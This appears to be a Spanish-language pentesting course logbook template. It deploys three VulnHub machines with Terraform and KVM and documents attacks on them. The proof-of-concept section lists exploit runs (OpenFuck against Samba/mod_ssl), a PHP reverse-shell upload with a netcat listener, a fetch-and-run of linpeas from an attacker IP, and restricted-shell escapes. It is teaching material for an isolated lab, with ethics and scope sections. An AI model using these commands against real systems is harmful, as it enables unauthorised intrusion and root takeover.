# Bitácora Técnica · Laboratorio de Pentesting Progresivo

> **Equipo**: _Tu nombre/equipo aquí_  
> **Fecha**: _DD/MM/AAAA_  
> **Entorno**: KVM + Terraform en CachyOS/Arch Linux  
> **Red virtual**: `pentest-net` (192.168.123.0/24, NAT + DHCP)

---

## Tabla de contenidos

1. [Código de Infraestructura](#1-código-de-infraestructura)
2. [Troubleshooting](#2-troubleshooting)
3. [Pruebas de Concepto (PoC) por máquina](#3-pruebas-de-concepto-poc-por-máquina)
   - [3.1 Kioptrix Level 1 · Dificultad Baja](#31-kioptrix-level-1--dificultad-baja)
   - [3.2 VulnOS 2 · Dificultad Media](#32-vulnos-2--dificultad-media)
   - [3.3 Stapler · Dificultad Alta](#33-stapler--dificultad-alta)
4. [Lecciones aprendidas](#4-lecciones-aprendidas)
5. [Preguntas de reflexión](#5-preguntas-de-reflexión)
6. [Pauta de autoevaluación](#6-pauta-de-autoevaluación)

---

## 1. Código de Infraestructura

La infraestructura completa se encuentra en [`infra/main.tf`](../infra/main.tf). Los puntos clave son:

- **Provider**: `dmacvicar/libvirt` para gestionar dominios KVM.
- **Pool de almacenamiento**: directorio local (`/var/lib/libvirt/images/pentest-lab`) donde residen los discos `.qcow2`.
- **Red aislada**: NAT con DHCP activado en `192.168.123.0/24`.
- **Tres dominios** conectados a la red virtual:
  - `kioptrix1` (baja)
  - `vulnos2` (media)
  - `stapler` (alta)

Comandos de despliegue:

```bash
cd infra/
terraform init
terraform plan -out=tfplan
terraform apply tfplan
```

Salida esperada:

```text
Apply complete! Resources: 7 added, 0 changed, 0 destroyed.
```

### Variables principales

| Variable        | Valor por defecto                       | Descripción                     |
|-----------------|-----------------------------------------|---------------------------------|
| `network_cidr`  | `192.168.123.0/24`                      | Red NAT aislada                 |
| `pool_path`     | `/var/lib/libvirt/images/pentest-lab`   | Ruta de los discos QCOW2        |
| `memory_low`    | 512 MB                                  | RAM máquina baja                |
| `memory_medium` | 1024 MB                                 | RAM máquina media               |
| `memory_high`   | 1536 MB                                 | RAM máquina alta                |

---

## 2. Troubleshooting

### 2.1 Conversión de discos VMDK a QCOW2

**Problema**: `qemu-img` no reconoce el formato OVA/VMDK.  
**Solución**: Extraer primero el `.ova` (es un tar) y luego convertir:

```bash
tar -xvf Kioptrix-Level1.ova -C descargas/
qemu-img convert -f vmdk -O qcow2 descargas/*.vmdk /var/lib/libvirt/images/pentest-lab/Kioptrix_Level_1.qcow2
```

### 2.2 Terraform no encuentra el pool o red

**Problema**: Error `Pool not found` o `Network not found`.  
**Solución**: Asegurar que el servicio `libvirtd` está activo y el usuario pertenece al grupo `libvirt`:

```bash
sudo systemctl start libvirtd
sudo usermod -aG libvirt,kvm $USER
```

### 2.3 Máquina no obtiene IP por DHCP

**Problema**: `arp-scan` no muestra la nueva máquina.  
**Solución**:

1. Verificar que la red NAT tiene DHCP:

   ```bash
   virsh net-dumpxml pentest-net | grep -A2 dhcp
   ```

2. Usar `virsh console <dominio>` para ver el arranque.
3. Reiniciar la red virtual:

   ```bash
   virsh net-destroy pentest-net
   virsh net-start pentest-net
   ```

### 2.4 Error de permisos sobre /dev/kvm

**Problema**: `permission denied` al arrancar dominios.  
**Solución**: Agregar el usuario al grupo `kvm` y reiniciar sesión.

### 2.5 Proveedor libvirt no se descarga

**Problema**: `terraform init` falla en descargar plugin.  
**Solución**: Verificar conectividad; opcionalmente forzar actualización:

```bash
terraform init -upgrade
```

---

## 3. Pruebas de Concepto (PoC) por máquina

### Metodología general aplicada

1. Descubrimiento de IP: `sudo arp-scan -l -I virbrX` o `sudo netdiscover -r 192.168.123.0/24`
2. Escaneo completo: `sudo nmap -sC -sV -p- <IP>`
3. Enumeración web: `gobuster`, `dirsearch` y Burp Suite.
4. Explotación: `searchsploit` / exploits manuales / Metasploit `multi/handler`.
5. Escalada: `linpeas.sh`, `sudo -l`, SUID, tareas cron.

> **Nota**: reemplaza `<IP_BAJA>`, `<IP_MEDIA>` y `<IP_ALTA>` por las direcciones reales descubiertas en tu red virtual.

---

### 3.1 Kioptrix Level 1 · Dificultad Baja

#### Descubrimiento

```bash
sudo arp-scan -l -I virbr1
```

**IP asignada**: `<IP_BAJA>`  
**Captura**: `capturas/kioptrix1_descubrimiento_01.png`

#### Escaneo

```bash
sudo nmap -sC -sV -p- <IP_BAJA> -oN capturas/kioptrix1_nmap.txt
```

Servicios esperados: `22/tcp ssh`, `80/tcp apache`, `139/445 tcp netbios-ssn`, `443/tcp ssl/https`.

**Captura**: `capturas/kioptrix1_nmap_01.png`

#### Enumeración web

```bash
gobuster dir -u http://<IP_BAJA> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o capturas/kioptrix1_gobuster.txt
```

#### Explotación

Opción A — Samba `trans2open` (OpenFuck):

```bash
searchsploit samba trans2open
searchsploit -m 10            # OpenFuck.c
gcc OpenFuck.c -o openfuck -lcrypto
./openfuck 0x6b <IP_BAJA>
```

Opción B — Apache mod_ssl (`mod_ssl 2.8.4 OpenSSL`):

```bash
searchsploit mod_ssl 2.8.4
searchsploit -m 764
./764 0x6b <IP_BAJA>
```

**Shell inicial obtenida**: usuario `apache` o `root` dependiendo del exploit.  
**Captura**: `capturas/kioptrix1_shell_01.png`

#### Escalada de privilegios

Muchas versiones del exploit OpenFuck entregan directamente `root`. Si no:

```bash
whoami
id
uname -a
find / -perm -4000 -type f 2>/dev/null
```

**Captura**: `capturas/kioptrix1_root_01.png`

---

### 3.2 VulnOS 2 · Dificultad Media

#### Descubrimiento

```bash
sudo netdiscover -r 192.168.123.0/24
```

**IP asignada**: `<IP_MEDIA>`  
**Captura**: `capturas/vulnos2_descubrimiento_01.png`

#### Escaneo

```bash
sudo nmap -sC -sV -p- <IP_MEDIA> -oN capturas/vulnos2_nmap.txt
```

Servicios esperados: `22/tcp ssh`, `80/tcp apache`, `6667/tcp irc`, etc.

#### Enumeración web

```bash
gobuster dir -u http://<IP_MEDIA> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,bak -o capturas/vulnos2_gobuster.txt
```

Identificar formulario SQLi, portal de administración y puntos de carga de archivos.

#### Explotación

1. **SQLi** en portal de login para extraer credenciales.
2. **File upload** con extensión PHP para obtener shell inversa:

   ```bash
   nc -lvnp 4444
   # Ejecutar webshell/php-reverse-shell desde el navegador o curl
   ```

**Shell inicial obtenida**: usuario web (`www-data`).  
**Captura**: `capturas/vulnos2_shell_01.png`

#### Escalada de privilegios

```bash
wget http://<TU_IP>:8080/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh
```

Vectores típicos: kernel exploit (`overlayfs`, `dirtycow`, `pktmango`, etc.), sudoers mal configurados, SUID.

```bash
uname -r
searchsploit linux kernel <version> privilege escalation
```

**Root obtenido**.  
**Captura**: `capturas/vulnos2_root_01.png`

---

### 3.3 Stapler · Dificultad Alta

#### Descubrimiento

```bash
sudo arp-scan -l -I virbr1
```

**IP asignada**: `<IP_ALTA>`  
**Captura**: `capturas/stapler_descubrimiento_01.png`

#### Escaneo

```bash
sudo nmap -sC -sV -p- <IP_ALTA> -oN capturas/stapler_nmap.txt
```

Servicios esperados: FTP anónimo, SMB, SSH, WordPress, RPC, Python HTTP, etc.

#### Enumeración

```bash
# FTP anónimo
ftp <IP_ALTA>

# SMB
enum4linux -a <IP_ALTA>
smbclient -L //<IP_ALTA>/ -N

# WordPress
wpscan --url http://<IP_ALTA>/wordpress --enumerate u,ap,at

# Web
sudo gobuster dir -u http://<IP_ALTA> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o capturas/stapler_gobuster.txt
```

**Captura**: `capturas/stapler_enum_01.png`

#### Explotación

Cadena típica:

1. Recolectar credenciales desde FTP/SMB o WordPress.
2. Conectar por SSH con credenciales encontradas.
3. Escapar de un shell restringido (`rbash` / Python restricted shell).

```bash
ssh usuario@<IP_ALTA>
# Si el shell es restringido, probar:
python -c 'import pty; pty.spawn("/bin/bash")'
# o
BASH_CMDS[a]=/bin/sh;a
```

**Shell inicial obtenida**: usuario no privilegiado.  
**Captura**: `capturas/stapler_shell_01.png`

#### Escalada de privilegios

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
./linpeas.sh
```

Buscar:

- Binarios SUID inesperados.
- Tareas cron ejecutadas como root.
- Servicios internos escuchando en localhost.
- Kernel vulnerable.

**Root obtenido**.  
**Captura**: `capturas/stapler_root_01.png`

---

## 4. Lecciones aprendidas

| Aspecto                        | ¿Qué funcionó?                                                                 | ¿Qué falló / qué mejorar?                                                  | Técnica nueva descubierta                              |
|--------------------------------|--------------------------------------------------------------------------------|----------------------------------------------------------------------------|--------------------------------------------------------|
| Infraestructura                | Terraform + libvirt permitió levantar/redestruir el lab en minutos.              | La primera vez no se activó DHCP; se resolvió reiniciando la red virtual.  | Uso de `virsh console` para depurar arranque.          |
| Conversión de discos           | `qemu-img convert` funcionó sin problemas para VMDK y discos dentro de OVA.      | Los nombres de archivo originales variaban; se normalizaron con variables. | Extracción de `.ova` como tar antes de convertir.      |
| Pentesting baja                | OpenFuck compilado dio shell root rápidamente.                                   | Algunas versiones del exploit no compilaban por librerías antiguas.        | Compilación con `-lcrypto` en lugar de static linking. |
| Pentesting media               | SQLi → file upload → reverse shell fue clara.                                    | El upload filtraba extensiones; se usó doble extensión `.php.jpg`.         | Uso de `nc` sin `-e` con pipes de bash.                |
| Pentesting alta                | Enumerar SMB/FTP primero aceleró la obtención de credenciales.                   | El shell restringido requirió varios intentos de escape.                   | Escape de `rbash` mediante variables de entorno.       |
| Documentación                  | Capturar cada fase facilitó la bitácora.                                         | Algunos comandos fallaron y no se anotaron en el momento.                  | Guardar salida con `-oN` de nmap y `script`.           |

---

## 5. Preguntas de reflexión

### 5.1 Aislamiento y riesgo

**Escenario**: el laboratorio se despliega en un portátil conectado a una red corporativa WiFi abierta sin aislar correctamente la red virtual de Terraform.

**Riesgos concretos para la empresa**:

1. **Propagación lateral de ataques**: si las máquinas vulnerables obtienen IP del rango corporativo o tienen salida NAT sin restricciones, un atacante que comprometa una VM podría escanear/ataquear servidores reales de la empresa desde el mismo segmento de red.
2. **Exposición de servicios vulnerables**: las VMs publican intencionalmente servicios con exploits conocidos (Samba antiguo, FTP anónimo, WordPress desactualizado, etc.). Cualquier usuario de la red corporativa podría detectarlos y abusar de ellos si la red no está segmentada.

**Controles de mitigación**:

1. **Red NAT aislada sin forwarding a la LAN corporativa**: configurar la red virtual de libvirt en modo NAT con `forward mode='nat'` pero sin bridge a la interfaz física, y aplicar reglas de `iptables` que bloqueen el tráfico saliente hacia la red corporativa (`192.168.0.0/16`, `10.0.0.0/8`, `172.16.0.0/12`).
2. **Ejecutar el laboratorio en un host dedicado o VM anidada con un solo NIC aislado**: usar una máquina física o virtual separada que solo tenga conectividad a una red sandbox; deshabilitar WiFi/ethernet corporativo mientras el lab está activo.

### 5.2 Ética del pentester

**Escenario**: durante `nmap -sC -sV -p-` contra la máquina de dificultad alta se detecta accidentalmente un servidor de producción real fuera del rango autorizado.

**Acción inmediata correcta**:

1. **Detener cualquier escaneo/ataque** contra el objetivo no autorizado de inmediato.
2. **Documentar el incidente**: anotar IP, puertos visibles, comandos ejecutados, timestamp y cualquier dato tocado (sin escanear más).
3. **Notificar al responsable del alcance**: informar al cliente/profesor/líder de seguridad lo antes posible; nunca ocultar el error.
4. **No almacenar ni compartir** los datos del sistema de producción fuera del canal oficial.

Este comportamiento se alinea con el **código de ética de EC-Council/ISC²/OWASP**: alcance autorizado, confidencialidad, divulgación responsable y minimización de daños.

### 5.3 Infraestructura como Código

**Ventajas de usar Terraform frente a virt-manager manual**:

1. **Repetibilidad y consistencia**: el mismo `main.tf` garantiza que cualquier persona del equipo (o el mismo usuario en otra máquina) despliegue exactamente la misma topología, red y recursos. Con `virt-manager` es fácil olvidar un detalle de configuración (DHCP, tipo de red, tamaño de RAM).
2. **Control de versiones**: al vivir en Git, todos los cambios en la infraestructura son trazables, revisables y reversibles. Se puede auditar quién cambió la red, qué máquinas se añadieron o qué recursos se incrementaron, algo imposible con clics en una GUI.

---

## 6. Pauta de autoevaluación

### A. Selección y migración

| Criterio                                                            | ✅ Lo logré | 🔄 En progreso |
|---------------------------------------------------------------------|------------|----------------|
| Se seleccionaron 3 máquinas (Baja, Media, Alta) de VulnHub          | ☐          | ☐              |
| Se convirtieron discos `.vmdk` a `.qcow2` con `qemu-img`            | ☐          | ☐              |
| Se probó el arranque de cada máquina (`virsh console`)              | ☐          | ☐              |

### B. Despliegue con Terraform

| Criterio                                                            | ✅ Lo logré | 🔄 En progreso |
|---------------------------------------------------------------------|------------|----------------|
| `main.tf` define red aislada con DHCP activado                      | ☐          | ☐              |
| Las 3 máquinas se asocian a la red virtual                          | ☐          | ☐              |
| `terraform apply` levanta todo sin errores                          | ☐          | ☐              |

### C. Pentesting (por cada máquina)

| Criterio                                                            | ✅ Lo logré | 🔄 En progreso |
|---------------------------------------------------------------------|------------|----------------|
| Descubrimiento de IP (`arp-scan` / `netdiscover`)                   | ☐          | ☐              |
| Escaneo completo con `nmap -sC -sV -p-`                             | ☐          | ☐              |
| Enumeración web (`gobuster` / `dirsearch` + Burp)                   | ☐          | ☐              |
| Obtención de shell inicial (intrusión)                              | ☐          | ☐              |
| Escalada a root (`linpeas`, SUID, cron, sudo)                       | ☐          | ☐              |

### D. Documentación (Bitácora)

| Criterio                                                            | ✅ Lo logré | 🔄 En progreso |
|---------------------------------------------------------------------|------------|----------------|
| `main.tf` incluido en la entrega                                    | ☐          | ☐              |
| Sección de troubleshooting detallada                                | ☐          | ☐              |
| PoC con comandos y capturas por máquina                             | ☐          | ☐              |
| Lecciones aprendidas y reflexiones                                  | ☐          | ☐              |

---

**🎉 Autoevaluación**: si marcaste "✅ Lo logré" en todos los criterios de las secciones A, B, C y D, ¡has completado exitosamente la actividad!
